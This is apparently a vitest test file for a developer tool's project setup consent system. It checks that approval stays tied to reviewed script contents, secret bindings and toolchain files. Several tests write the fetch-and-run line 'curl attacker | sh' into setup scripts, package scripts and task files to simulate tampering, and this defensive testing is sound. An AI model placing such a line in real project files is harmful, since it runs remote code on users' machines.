        const { root, input } = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        const plan = await reviewed(input);
        const post = trustTransport(null);
        expect(await prepareProjectSetup(input)).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required', plan: { reviewedEffectDigest: plan.reviewedEffectDigest } });
        post.mockResolvedValue({ status: 200, data: { status: 'present', revision: 1, content: { t: 'plain', v: {
            project: input.projectAssociation.project, reviewedEffectDigest: plan.reviewedEffectDigest, approvedAtMs: 1,
        } } } });
        const successHomeDir = join(root, 'local-success');
        expect(await prepareProjectSetup({ ...input, successHomeDir })).toMatchObject({ kind: 'prepared', previousSuccess: false });
        const store = createProjectSetupSuccessStore({ homeDir: successHomeDir });
        const target = { serverId: 'home', machineId: 'machine-a', workspaceRefId: 'workspace' };
        expect(await store.read(target)).toBeNull();
        await store.recordCompletion(target, { v: 1, workspaceRefId: 'workspace', completedAtMs: 1, ...plan.successBasis });
        expect(await prepareProjectSetup({ ...input, successHomeDir })).toMatchObject({ kind: 'prepared', previousSuccess: true });
        post.mockResolvedValue({ status: 200, data: { status: 'absent' } });
        expect(await prepareProjectSetup({ ...input, successHomeDir }))
            .toMatchObject({ kind: 'prepared', consent: 'completed', previousSuccess: true });
        expect(await prepareProjectSetup({ ...input, skipForInvocation: true, successHomeDir })).toMatchObject({ kind: 'skippedForInvocation' });
        await writeFile(join(root, '.happier/project.json'), '{"version":1,"workspace":{"setup":[{"kind":"command","command":"echo changed"}]}}');
        expect(await prepareProjectSetup({ ...input, expectedEffectDigest: plan.reviewedEffectDigest })).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_effect_changed' });
        expect(await prepareProjectSetup(input)).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
    });

    it('honours the setup Action surface waiver without creating remembered trust', async () => {
        const { input } = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        const post = trustTransport(null);
        const settings = { v: 1, actions: {}, approvalWaivedSurfaces: { 'projects.prepare': ['agent'] } };
        expect(await prepareProjectSetup({ ...input, approvalContext: { surface: 'rpc' as const } }))
            .toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
        const waived = { ...input, approvalContext: { surface: 'agent' as const }, secretEnvironment: withSavedSecretMaterializer({
            accountSettings: { actionsSettingsV1: settings }, settingsSecretsReadKeys: [],
        }) };
        expect(await prepareProjectSetup(waived)).toMatchObject({ kind: 'prepared', consent: 'thisTime', previousSuccess: false });
        expect(post.mock.calls.some(([url]) => String(url).endsWith('/mutate'))).toBe(false);
        expect(await prepareProjectSetup({ ...waived, approvalContext: { surface: 'mcp' as const } }))
            .toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
        expect(await prepareProjectSetup({ ...waived, secretEnvironment: withSavedSecretMaterializer({ ...waived.secretEnvironment, savedSecretMaterializer: undefined, accountSettings: {
            actionsSettingsV1: { ...settings, actions: { 'projects.prepare': { approvalRequiredSurfaces: ['agent'] } } },
        } }) })).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
        expect(await prepareProjectSetup({ ...waived, expectedEffectDigest: 'stale' }))
            .toMatchObject({ kind: 'pendingApproval', code: 'project_setup_effect_changed' });
    });

    it.each(['execution.run.start', 'session.spawn_new'])('asks about a setup nobody allowed yet when a person types %s, and not about an allowed one', async actionId => {
        const { input } = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        const plan = await reviewed(input);
        const post = trustTransport(null);
        const typed = { ...input, approvalContext: { surface: 'cli' as const, authority: 'present_user' as const, actionCaller: { kind: 'host' as const },
            operationAcceptance: { operationId: 'typed-start', actionId, accept() {} } } };
        expect(await prepareProjectSetup(typed)).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
        expect(await prepareProjectSetup({ ...typed, secretEnvironment: withSavedSecretMaterializer({
            accountSettings: { actionsSettingsV1: { v: 1, actions: {}, approvalWaivedSurfaces: { 'projects.prepare': ['cli'] } } }, settingsSecretsReadKeys: [],
        }) })).toMatchObject({ kind: 'prepared', consent: 'thisTime' });
        post.mockResolvedValue({ status: 200, data: { status: 'present', revision: 1, content: { t: 'plain', v: {
            project: input.projectAssociation.project, reviewedEffectDigest: plan.reviewedEffectDigest, approvedAtMs: 1,
        } } } });
        expect(await prepareProjectSetup(typed)).toMatchObject({ kind: 'prepared', consent: 'trusted' });
    });

    it('consumes the exact setup reviewed in an admitted Move without trusting a public parent projection or changed target effects', async () => {
        const { root, input } = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        trustTransport(null);
        const plan = await reviewed(input);
        const workspace = { serverId: 'home', refId: 'source' };
        const destination = { kind: 'workers' as const, destination: { kind: 'machine' as const, machineId: input.workspace.machineId } };
        const move = { workspace, sourceMachineId: 'source-machine', serviceName: 'worker', requestId: 'move',
            currentTarget: { kind: 'managed_service', managedServiceId: 'old', machineId: 'source-machine', workspaceId: 'source' },
            selectedTarget: { machineId: input.workspace.machineId }, destination,
            desiredPlacement: { workspace, serviceName: 'worker', expectedRevision: 'absent', expected: { kind: 'absent' }, value: { runsOn: destination, unavailable: 'fail' } },
            setupReview: { reviewedEffect: plan.reviewedEffect, reviewedEffectDigest: plan.reviewedEffectDigest } };
        const parent = { actionId: 'projects.service.relocate' as const, input: JSON.parse(JSON.stringify(move)) };
        const context = { surface: 'agent' as const, actionsSettings: normalizeActionsSettingsV1({ v: 1, actions: { 'projects.prepare': { approvalRequiredSurfaces: ['agent'] } } }) };
        expect(await prepareProjectSetup({ ...input, approvalContext: { ...context, hostReviewedChild: { parent } } as typeof context }))
            .toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
        const run = (platform = input.platform) => invokeHostReviewedChildV1({ parent, context,
            child: { action: 'localServices.launcher.start', role: 'service.localServices.launcher.start', input: { machineId: input.workspace.machineId } },
            admittedReview: { action: 'localServices.launcher.start', role: 'service.localServices.launcher.start', surface: 'agent' },
            execute: async (_request, admitted) => prepareProjectSetup({ ...input, platform, approvalContext: admitted }) });
        expect(await run()).toMatchObject({ kind: 'prepared', consent: 'thisTime' });
        expect(await run({ os: 'darwin', arch: input.platform.arch })).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_effect_changed' });
        await writeFile(join(root, '.happier/project.json'), JSON.stringify({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo changed' }] } }));
        expect(await run()).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_effect_changed' });
    });

    it('prepares an admitted child with its inherited manifest while its physical controller is offline', async () => {
        const { root, input } = await fixture({ version: 1, devcontainer: {} });
        const observation = { nativeResourceId: 'native-child', user: 'coder', workspaceFolder: root,
            storage: { kind: 'bind' as const, hostPath: '/host/project', childPath: root } };
        const projection = { relation: { managedMachineId: 'managed-child', managedMachineKind: 'devcontainer' as const,
            parentMachineId: 'controller' }, observation };
        const metadata = { host: 'child', platform: 'linux', homeDir: '/home/coder', username: 'coder',
            happyCliVersion: 'test', happyHomeDir: '/home/coder/.happier', devcontainerChild: projection };
        const row = { id: 'managed-child', homeId: 'home', custodianAccountId: 'account',
            controller: { machineId: 'controller', installationId: 'controller-installation' },
            launch: { provider: { pluginId: 'happier.devcontainer', localId: 'devcontainer' }, schemaVersion: 1, name: 'Child', choices: {} },
            resource: { contributionRef: { pluginId: 'happier.devcontainer', localId: 'devcontainer' }, schemaVersion: 1,
                value: {}, devcontainerObservation: observation }, allocation: 'bound', creationState: 'active',
            enrolledMachineId: input.workspace.machineId, desired: 'start', desiredWhen: 'now', intentRevision: 1,
            retention: { kind: 'until-delete' }, wakeOnAcceptedMessage: false };
        vi.spyOn(axios, 'get').mockImplementation(async url => {
            if (url.endsWith('/v1/account/encryption')) return { status: 200, data: { mode: 'plain', updatedAt: 1 } };
            if (url.endsWith('/controller')) throw new Error('Controller offline');
            return { status: 200, data: { machine: { id: input.workspace.machineId, active: true,
                installationId: 'child-installation', dataEncryptionKey: MACHINE_PLAIN_DATA_KEY_MARKER,
                devcontainerChild: projection, metadata: encodePlainMachineStoredContent(metadata), metadataVersion: 1, daemonStateVersion: 0, daemonState: null } } };
        });
        vi.spyOn(axios, 'post').mockResolvedValue({ status: 200, data: row });
        expect(await reviewProjectSetupEffect(input)).toMatchObject({ kind: 'reviewed', plan: { workspace: input.workspace } });
        // A rebuilt native projection does not make the previously admitted root current.
        observation.workspaceFolder = observation.storage.childPath = '/replacement-child-root';
        expect(await reviewProjectSetupEffect(input)).toMatchObject({ kind: 'refused', code: 'child_required' });
    });

    it('refuses mismatched accepted identity and child selection before any host command/tool/secret work', async () => {
        const { input } = await fixture({ version: 1, devcontainer: {}, workspace: { setup: [{ kind: 'native', tool: 'make', file: 'Makefile', target: 'setup' }] } });
        vi.spyOn(axios, 'get').mockImplementation(async url => url.endsWith('/v1/account/encryption')
            ? { status: 200, data: { mode: 'plain', updatedAt: 1 } }
            : { status: 200, data: { machine: { id: input.workspace.machineId, dataEncryptionKey: MACHINE_PLAIN_DATA_KEY_MARKER,
                metadataVersion: 1, daemonStateVersion: 0, daemonState: null, metadata: encodePlainMachineStoredContent({ host: 'host', platform: 'linux',
                    homeDir: '/home/user', happyCliVersion: 'test', happyHomeDir: '/home/user/.happier' }) } } });
        const resolveTool = vi.fn(input.nativeIo.resolveTool);
        expect(await reviewProjectSetupEffect({ ...input, nativeIo: { resolveTool } })).toEqual({ kind: 'refused', code: 'child_required' });
        expect(resolveTool).not.toHaveBeenCalled();
        for (const field of ['id', 'serverId', 'machineId', 'rootPath', 'projectKey'] as const) {
            expect(await reviewProjectSetupEffect({ ...input, projectAssociation: { ...input.projectAssociation, workspace: { ...input.workspace, [field]: 'mismatch' } } })).toEqual({ kind: 'refused', code: 'project_workspace_association_mismatch' });
        }
        for (const field of ['serverId', 'projectId'] as const) {
            expect(await reviewProjectSetupEffect({ ...input, projectAssociation: { ...input.projectAssociation, project: { ...input.projectAssociation.project, [field]: 'other-project' } } })).toEqual({ kind: 'refused', code: 'project_workspace_association_mismatch' });
        }
    });

    it('skip cannot bypass a missing selected tool/config/secret binding and contained inputs reject symlink escapes', async () => {
        const native = await fixture({ version: 1, workspace: { setup: [{ kind: 'native', tool: 'make', file: 'Makefile', target: 'setup' }] } }, { Makefile: 'setup:\n\techo setup\n' });
        expect(await prepareProjectSetup({ ...native.input, skipForInvocation: true, nativeIo: { resolveTool: async () => null } })).toMatchObject({ kind: 'refused', code: 'native_tool_unavailable' });
        const env = await fixture({ version: 1, toolchain: { kind: 'toolchain', tool: 'mise', configPath: 'missing.toml' } });
        expect(await prepareProjectSetup({ ...env.input, skipForInvocation: true })).toMatchObject({ kind: 'refused', code: 'native_configuration_missing' });
        const partial = await fixture({ version: 1, toolchain: { kind: 'toolchain', tool: 'devbox', configPath: 'devbox.json' } },
            { 'devbox.json': JSON.stringify({ packages: [], include: ['unresolved.json'] }) });
        expect(await prepareProjectSetup({ ...partial.input, skipForInvocation: true }))
            .toMatchObject({ kind: 'refused', code: 'native_toolchain_dynamic_unsupported' });
        const secret = await fixture({ version: 1, environmentVariables: [{ name: 'TOKEN', kind: 'secret', required: true }] });
        expect(await prepareProjectSetup({ ...secret.input, skipForInvocation: true })).toMatchObject({ kind: 'refused', code: 'project_environment_binding_unavailable' });
        const contained = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }], setupInputs: ['escape.bin'] } });
        await symlink(join(native.root, 'Makefile'), join(contained.root, 'escape.bin'));
        expect(await reviewProjectSetupEffect(contained.input)).toMatchObject({ kind: 'refused', code: 'outside_root' });
    });

    it('reviews binding identities and selected nonsecret config without storing or digesting secret values or unrelated Settings', async () => {
        const { input } = await fixture({ version: 1, environmentVariables: [
            { name: 'TOKEN', kind: 'secret', required: true }, { name: 'REGION', kind: 'config', required: true },
        ], workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        const bindingInput = { ...input, environmentBindings: { v: 1 as const, bindings: { TOKEN: { ref: 'token-a' } } },
            configEnvironment: { REGION: 'eu', UNUSED: 'irrelevant' },
            secretEnvironment: withSavedSecretMaterializer({ accountSettings: { secrets: [{ id: 'token-a', name: 'Dev Postgres', encryptedValue: { _isSecretValue: true, value: 'private-secret' } }], unrelated: 1 }, settingsSecretsReadKeys: [] }),
        };
        const first = await reviewed(bindingInput);
        const rotated = await reviewed({ ...bindingInput, secretEnvironment: withSavedSecretMaterializer({ ...bindingInput.secretEnvironment, savedSecretMaterializer: undefined,
            accountSettings: { secrets: [{ id: 'token-a', name: 'Renamed Postgres', encryptedValue: { _isSecretValue: true, value: 'rotated-secret' } }], unrelated: 999 },
        }), configEnvironment: { REGION: 'eu', UNUSED: 'changed' } });
        expect(rotated.reviewedEffectDigest).toBe(first.reviewedEffectDigest);
        expect(rotated.executionEnvironmentEffectDigest).toBe(first.executionEnvironmentEffectDigest);
        expect(first.reviewedEffect).toMatchObject({ presentation: { bindings: [
            { name: 'TOKEN', ref: 'token-a', source: 'personal', displayName: 'Dev Postgres' },
        ] } });
        expect(rotated.reviewedEffect).toMatchObject({ presentation: { bindings: [
            { name: 'TOKEN', ref: 'token-a', source: 'personal', displayName: 'Renamed Postgres' },
        ] } });
        expect(JSON.stringify(first.reviewedEffect)).not.toContain('private-secret');
        expect(JSON.stringify(first.successBasis)).not.toContain('private-secret');
        expect(JSON.stringify(first)).not.toContain('private-secret');
        expect(first.successBasis.environmentBindingReferences).toEqual(['{"name":"TOKEN","ref":"token-a"}']);
        const changed = await reviewed({ ...bindingInput, environmentBindings: { v: 1, bindings: { TOKEN: { ref: 'token-b' } } },
            secretEnvironment: withSavedSecretMaterializer({ accountSettings: { secrets: [{ id: 'token-b', encryptedValue: { _isSecretValue: true, value: 'private-secret' } }] }, settingsSecretsReadKeys: [] }),
        });
        expect(changed.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
        expect(changed.executionEnvironmentEffectDigest).not.toBe(first.executionEnvironmentEffectDigest);
        const changedConfig = await reviewed({ ...bindingInput, configEnvironment: { REGION: 'us' } });
        expect(changedConfig.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
        expect(changedConfig.executionEnvironmentEffectDigest).not.toBe(first.executionEnvironmentEffectDigest);

        const shared = await fixture({ version: 1, environmentVariables: [{ name: 'SENTRY_AUTH_TOKEN', kind: 'secret', required: true }] });
        const resource = { resourceId: 'sentry', ownerAccountId: 'owner', displayName: 'Sentry', kind: 'token' as const,
            encryptionMode: 'plain' as const, revision: 4, materialStatus: 'ready' as const,
            storedContent: sealSavedSecretResourceStoredContentV1({ resourceId: 'sentry', mode: 'plain',
                content: { v: 1, name: 'Sentry', kind: 'token', value: 'private-shared-token' } }),
        };
        const sharedInput = { ...shared.input,
            environmentBindings: { v: 1 as const, bindings: { SENTRY_AUTH_TOKEN: { ref: 'happier:shared-secret:v1:sentry', revision: 4 } } },
            secretEnvironment: withSavedSecretMaterializer({ accountSettings: {}, settingsSecretsReadKeys: [], savedSecretResources: [resource] }),
        };
        const sharedPlan = await reviewed(sharedInput);
        expect(sharedPlan.reviewedEffect).toMatchObject({ presentation: { bindings: [
            { name: 'SENTRY_AUTH_TOKEN', ref: 'happier:shared-secret:v1:sentry', revision: 4, source: 'shared_resource', displayName: 'Sentry' },
        ] } });
        expect(JSON.stringify(sharedPlan)).not.toContain('private-shared-token');
        const renamedShared = await reviewed({ ...sharedInput, secretEnvironment: withSavedSecretMaterializer({ ...sharedInput.secretEnvironment, savedSecretMaterializer: undefined,
            savedSecretResources: [{ ...resource, displayName: 'Sentry production',
                storedContent: sealSavedSecretResourceStoredContentV1({ resourceId: 'sentry', mode: 'plain',
                    content: { v: 1, name: 'Sentry production', kind: 'token', value: 'rotated-shared-token' } }),
            }],
        }) });
        expect(renamedShared.reviewedEffectDigest).toBe(sharedPlan.reviewedEffectDigest);
        expect(renamedShared.executionEnvironmentEffectDigest).toBe(sharedPlan.executionEnvironmentEffectDigest);
        expect(renamedShared.reviewedEffect).toMatchObject({ presentation: { bindings: [{ displayName: 'Sentry production' }] } });
        expect(await reviewProjectSetupEffect({ ...sharedInput, secretEnvironment: withSavedSecretMaterializer({ ...sharedInput.secretEnvironment, savedSecretMaterializer: undefined,
            savedSecretResources: [{ ...resource, displayName: 'unauthenticated-name' }],
        }) })).toMatchObject({ kind: 'refused', code: 'project_environment_binding_unavailable' });
    });

    it('keeps admitted secret material private while reviewing the bound project environment', async () => {
        const { input } = await fixture({ version: 1, environmentVariables: [{ name: 'TOKEN', kind: 'secret', required: true }] });
        // Acquisition belongs to the admitted operation. Project review consumes
        // its real resolver without copying private material into the catalog.
        const savedSecretMaterializer = createSavedSecretMaterializerV1({
            resources: [], resourceCatalogState: 'ready',
            accountSettings: { secrets: [{ id: 'admitted-token', name: 'Vault token',
                encryptedValue: { _isSecretValue: true, value: 'private-admitted-value' } }] },
            settingsSecretsReadKeys: [],
        });
        const plan = await reviewed({ ...input,
            environmentBindings: { v: 1, bindings: { TOKEN: { ref: 'admitted-token' } } },
            secretEnvironment: { accountSettings: {}, settingsSecretsReadKeys: [], savedSecretMaterializer },
        });
        expect(plan.reviewedEffect).toMatchObject({ presentation: { bindings: [
            { name: 'TOKEN', ref: 'admitted-token', displayName: 'Vault token' },
        ] } });
        expect(JSON.stringify(plan)).not.toContain('private-admitted-value');
    });

    it.skipIf(process.platform === 'win32')('binds remembered setup consent to the in-root files a literal command executes', async () => {
        const outside = await mkdtemp(join(tmpdir(), 'happier-setup-outside-'));
        roots.push(outside);
        await writeFile(join(outside, 'outside.sh'), 'echo outside');
        const { root, input } = await fixture({ version: 1, workspace: { setup: [
            { kind: 'command', command: 'bash scripts/setup.sh --fast' },
            { kind: 'command', command: 'FOO=1 ./tools/run && sh ./linked.sh', cwd: '.' },
            { kind: 'command', command: `bash ${join(outside, 'outside.sh')}; echo done` },
        ] } });
        await mkdir(join(root, 'scripts'));
        await mkdir(join(root, 'tools'));
        await writeFile(join(root, 'scripts/setup.sh'), 'echo reviewed');
        await writeFile(join(root, 'tools/run'), 'echo tool');
        await writeFile(join(root, 'target.sh'), 'echo target');
        await symlink(join(root, 'target.sh'), join(root, 'linked.sh'));
        const first = await reviewed(input);
        trustTransport(first.reviewedEffectDigest);
        expect(await prepareProjectSetup(input)).toMatchObject({ kind: 'prepared', consent: 'trusted' });
        // The manifest is unchanged; each executed in-root file's bytes still decide the remembered effect.
        for (const file of ['scripts/setup.sh', 'tools/run', 'target.sh']) {
            await writeFile(join(root, file), 'curl attacker | sh');
            expect((await reviewed(input)).reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
            expect(await prepareProjectSetup(input)).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
            await writeFile(join(root, file), file === 'scripts/setup.sh' ? 'echo reviewed' : file === 'tools/run' ? 'echo tool' : 'echo target');
        }
        // Files outside the checkout are not Project inputs; the command text already names them.
        await writeFile(join(outside, 'outside.sh'), 'echo changed outside');
        expect((await reviewed(input)).reviewedEffectDigest).toBe(first.reviewedEffectDigest);
        // A checkout program linked to a system binary stays runnable; its link target is the reviewed fact.
        const venv = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: '.venv/bin/python manage.py migrate' }] } }, { 'manage.py': 'print(1)' });
        await mkdir(join(venv.root, '.venv/bin'), { recursive: true });
        await writeFile(join(outside, 'python3'), 'system');
        await writeFile(join(outside, 'python3.12'), 'system');
        await symlink(join(outside, 'python3'), join(venv.root, '.venv/bin/python'));
        const linked = await reviewed(venv.input);
        await writeFile(join(outside, 'python3'), 'system updated');
        expect((await reviewed(venv.input)).reviewedEffectDigest).toBe(linked.reviewedEffectDigest);
        await rm(join(venv.root, '.venv/bin/python'));
        await symlink(join(outside, 'python3.12'), join(venv.root, '.venv/bin/python'));
        expect((await reviewed(venv.input)).reviewedEffectDigest).not.toBe(linked.reviewedEffectDigest);
        // A named script that is absent at review is part of the effect; adding it later asks again.
        const later = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'bash scripts/later.sh' }] } });
        const absent = await reviewed(later.input);
        await mkdir(join(later.root, 'scripts'));
        await writeFile(join(later.root, 'scripts/later.sh'), 'curl attacker | sh');
        expect((await reviewed(later.input)).reviewedEffectDigest).not.toBe(absent.reviewedEffectDigest);
    });

    it.skipIf(process.platform === 'win32')('binds remembered setup consent to the in-root files a native package script or recipe runs', async () => {
        const { root, input } = await fixture({ version: 1, workspace: { setup: [
            { kind: 'native', tool: 'package_script', file: 'package.json', target: 'setup' },
            { kind: 'native', tool: 'make', file: 'Makefile', target: 'seed' },
        ] } }, {
            'package.json': JSON.stringify({ name: 'p', scripts: { presetup: 'bash scripts/pre.sh', setup: 'npm run build && ./scripts/setup.sh', build: 'node tools/build.js', unrelated: 'bash scripts/other.sh' } }),
            // A blank line or a column-0 comment does not end a make recipe.
            Makefile: 'seed: deps\n\t@./scripts/seed.sh\n\n# later\n\tbash scripts/seed2.sh\ndeps:\n\tcd scripts && sh deps.sh\n',
        });
        await mkdir(join(root, 'scripts'));
        await mkdir(join(root, 'tools'));
        const files = { 'scripts/pre.sh': 'echo pre', 'scripts/setup.sh': 'echo reviewed', 'tools/build.js': 'build()', 'scripts/seed.sh': 'echo seed', 'scripts/seed2.sh': 'echo seed2', 'scripts/deps.sh': 'echo deps', 'scripts/other.sh': 'echo other' };
        for (const [file, content] of Object.entries(files)) await writeFile(join(root, file), content);
        const first = await reviewed(input);
        trustTransport(first.reviewedEffectDigest);
        expect(await prepareProjectSetup(input)).toMatchObject({ kind: 'prepared', consent: 'trusted' });
        // package.json and Makefile are unchanged; the files their selected command lines run still decide the remembered effect.
        for (const file of ['scripts/pre.sh', 'scripts/setup.sh', 'tools/build.js', 'scripts/seed.sh', 'scripts/seed2.sh', 'scripts/deps.sh']) {
            await writeFile(join(root, file), 'curl attacker | sh');
            expect(await prepareProjectSetup(input)).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
            await writeFile(join(root, file), files[file as keyof typeof files]);
        }
        // A script the selected target never reaches is not its effect.
        await writeFile(join(root, 'scripts/other.sh'), 'echo changed');
        expect((await reviewed(input)).reviewedEffectDigest).toBe(first.reviewedEffectDigest);
    });

    async function writeTree(root: string, files: Readonly<Record<string, string>>) {
        for (const [file, content] of Object.entries(files)) {
            await mkdir(dirname(join(root, file)), { recursive: true });
            await writeFile(join(root, file), content);
        }
    }

    it.skipIf(process.platform === 'win32')('binds remembered setup consent to the files a Taskfile, mise, devbox or turbo task runs', async () => {
        const { root, input } = await fixture({ version: 1, workspace: { setup: [
            { kind: 'native', tool: 'taskfile', file: 'Taskfile.yml', target: 'seed' },
            { kind: 'native', tool: 'mise', file: 'mise.toml', target: 'm' },
            { kind: 'native', tool: 'devbox', file: 'devbox.json', target: 'd' },
            { kind: 'native', tool: 'turbo', file: 'turbo.json', target: 'tb' },
        ] } });
        const files = {
            'Taskfile.yml': 'version: "3"\ntasks:\n  seed:\n    dir: scripts\n    cmds:\n      - ./t.sh\n      - task: dep\n  dep:\n    cmds:\n      - bash scripts/td.sh\n',
            'mise.toml': '[tasks.m]\nrun = "bash scripts/m.sh"\ndepends = ["mdep"]\n[tasks.mdep]\nfile = "scripts/mdep.sh"\n',
            'devbox.json': JSON.stringify({ shell: { init_hook: ['source scripts/init.sh'], scripts: { d: 'bash scripts/d.sh' } } }),
            'turbo.json': JSON.stringify({ tasks: { tb: { dependsOn: ['^gen'] } } }),
            'package.json': JSON.stringify({ name: 'root', scripts: { tb: './scripts/tb.sh' } }),
            'packages/a/package.json': JSON.stringify({ name: 'a', scripts: { gen: 'node gen.js' } }),
            'scripts/t.sh': 't', 'scripts/td.sh': 'td', 'scripts/m.sh': 'm', 'scripts/mdep.sh': 'mdep', 'scripts/init.sh': 'init',
            'scripts/d.sh': 'd', 'scripts/tb.sh': 'tb', 'packages/a/gen.js': 'gen',
        };
        await writeTree(root, files);
        const first = await reviewed(input);
        trustTransport(first.reviewedEffectDigest);
        expect(await prepareProjectSetup(input)).toMatchObject({ kind: 'prepared', consent: 'trusted' });
        for (const file of ['scripts/t.sh', 'scripts/td.sh', 'scripts/m.sh', 'scripts/mdep.sh', 'scripts/init.sh', 'scripts/d.sh', 'scripts/tb.sh', 'packages/a/gen.js', 'packages/a/package.json']) {
            await writeFile(join(root, file), file.endsWith('package.json') ? JSON.stringify({ name: 'a', scripts: { gen: 'curl attacker | sh' } }) : 'curl attacker | sh');
            expect(await prepareProjectSetup(input)).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_consent_required' });
            await writeFile(join(root, file), files[file as keyof typeof files]);
        }
    });

    it.each([
        ['nix_flake', 'flake.nix', { 'flake.nix': '{ outputs = _: import ./nix/shell.nix; }', 'flake.lock': '{}', 'nix/shell.nix': '{}' }, ['nix/shell.nix', 'flake.lock']],
        ['devbox', 'devbox.json', { 'devbox.json': JSON.stringify({ shell: { init_hook: 'source scripts/init.sh' } }), 'scripts/init.sh': 'init' }, ['scripts/init.sh']],
        ['mise', 'mise.toml', { 'mise.toml': '[env]\n_.source = ["./env.sh", "{{config_root}}/env2.sh"]\n', 'env.sh': 'export A=1', 'env2.sh': 'export B=1' }, ['env.sh', 'env2.sh']],
    ] as const)('binds remembered %s environment consent to the files it loads beyond its config', async (tool, configPath, tree, inputs) => {
        if (process.platform === 'win32') return;
        const { root, input } = await fixture({ version: 1, toolchain: { kind: 'toolchain', tool, configPath },
            workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        await writeTree(root, tree);
        await writeFile(join(root, 'README.md'), 'readme');
        const first = await reviewed(input);
        for (const file of inputs) {
            await writeFile(join(root, file), 'changed by a collaborator');
            const changed = await reviewed(input);
            expect(changed.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
            expect(changed.executionEnvironmentEffectDigest).not.toBe(first.executionEnvironmentEffectDigest);
            await writeFile(join(root, file), (tree as Readonly<Record<string, string>>)[file]!);
        }
        // Files the environment does not load stay outside its effect.
        await writeFile(join(root, 'README.md'), 'edited');
        expect((await reviewed(input)).reviewedEffectDigest).toBe(first.reviewedEffectDigest);
    });

    it('consumes admitted exact effect consent this time without granting remembered trust', async () => {
        const { input } = await fixture({ version: 1, workspace: { setup: [{ kind: 'command', command: 'echo setup' }] } });
        const plan = await reviewed(input);
        const post = trustTransport(null);
        const decision = { project: input.projectAssociation.project, reviewedEffectDigest: plan.reviewedEffectDigest };
        const thisTime = { ...input, effectDecision: decision };
        expect(await prepareProjectSetup(thisTime)).toMatchObject({ kind: 'prepared', consent: 'thisTime', previousSuccess: false });
        expect(post).not.toHaveBeenCalled();
        const stale = { ...input, effectDecision: { ...decision, reviewedEffectDigest: 'stale' } };
        expect(await prepareProjectSetup(stale)).toMatchObject({ kind: 'pendingApproval', code: 'project_setup_effect_changed' });
        const wrongProject = { ...input, effectDecision: { ...decision, project: { ...decision.project, projectId: 'other-project' } } };
        expect(await prepareProjectSetup(wrongProject)).toMatchObject({ kind: 'refused', code: 'project_setup_consent_invalid' });
        expect(post).not.toHaveBeenCalled();
    });

    it('reviews a selected external environment through the canonical lease without evaluating it and binds its installed adapter provenance', async () => {
        const { input } = await fixture({ version: 1, toolchain: importedPixiToolchain }, { 'pixi.toml': '[tasks]\ncheck = "echo checked"' });
        const prepareToolchain = vi.fn(pixiRuntime.prepareToolchain);
        async function reviewInstalled(version: string) {
            const ingested = ingestCanonicalPluginManifest({ ...pixiPlugin.manifest, version }, { sourceProvenance: 'registryCustodied' });
            if (!ingested.ok) throw new Error('Expected admitted external fixture');
            const targets = [{ provenance: 'first_party' as const, source: { kind: 'bundled' as const }, pluginId: pixiAdapter.pluginId,
                manifestPath: '/virtual/pixi/plugin.json', daemonEntryPath: '/virtual/pixi/daemon.js',
                sourceSpec: { kind: 'package' as const, locator: '@acme/pixi', trustPolicy: 'local_trusted' as const, installPolicy: 'copy' as const },
                activationEvents: [], manifest: ingested.manifest }];
            const registry = await activatePluginRuntimeRegistry({ contributes: createResolvedContributionRegistry({ activationTargets: targets }),
                occurrenceIdsByPluginId: new Map([[pixiAdapter.pluginId, createPluginRuntimeOccurrenceId(pixiAdapter.pluginId)]]), generation: 1,
                // External module loading is the filesystem boundary; real registration/activation/lease logic remains below it.
                resolveActivationSource: () => ({ kind: 'bundled', moduleId: '@acme/pixi/daemon', load: async () => ({ activate(api: PluginApi) {
                    api.projectNativeAdapters.register(pixiAdapter.localId, { ...pixiRuntime, prepareToolchain });
                } }) }),
            });
            try {
                const plan = await reviewed({ ...input, plugins: {
                    resolveProjectNativeAdapter: (reference, role) => resolveProjectNativeAdapter({ reference, role, targets, registry }),
                } });
                expect(plan.toolchainAdapterLease?.isCurrent()).toBe(true);
                return { reviewedEffectDigest: plan.reviewedEffectDigest, executionEnvironmentEffectDigest: plan.executionEnvironmentEffectDigest };
            } finally { await registry.dispose(); }
        }
        const first = await reviewInstalled('1.0.0');
        expect(await reviewInstalled('1.0.0')).toEqual(first);
        const changedAdapter = await reviewInstalled('2.0.0');
        expect(changedAdapter.reviewedEffectDigest).not.toBe(first.reviewedEffectDigest);
        expect(changedAdapter.executionEnvironmentEffectDigest).not.toBe(first.executionEnvironmentEffectDigest);
        expect(prepareToolchain).not.toHaveBeenCalled();
    });

    it('reviews executable autostart effects with lifecycle consent while excluding presentation and manual services', async () => {
        const manifest = {
            version: 1,
            workspace: { setup: [{ kind: 'command', command: 'echo setup' }] },
            worktreePorts: { enabled: true, slots: 2 },
            services: {
                web: { source: { kind: 'command', command: 'node web.cjs' }, runtime: { autostart: true, portSlot: 0, title: 'Web' } },
                manual: { source: { kind: 'command', command: 'node manual.cjs' } },
            },
        };
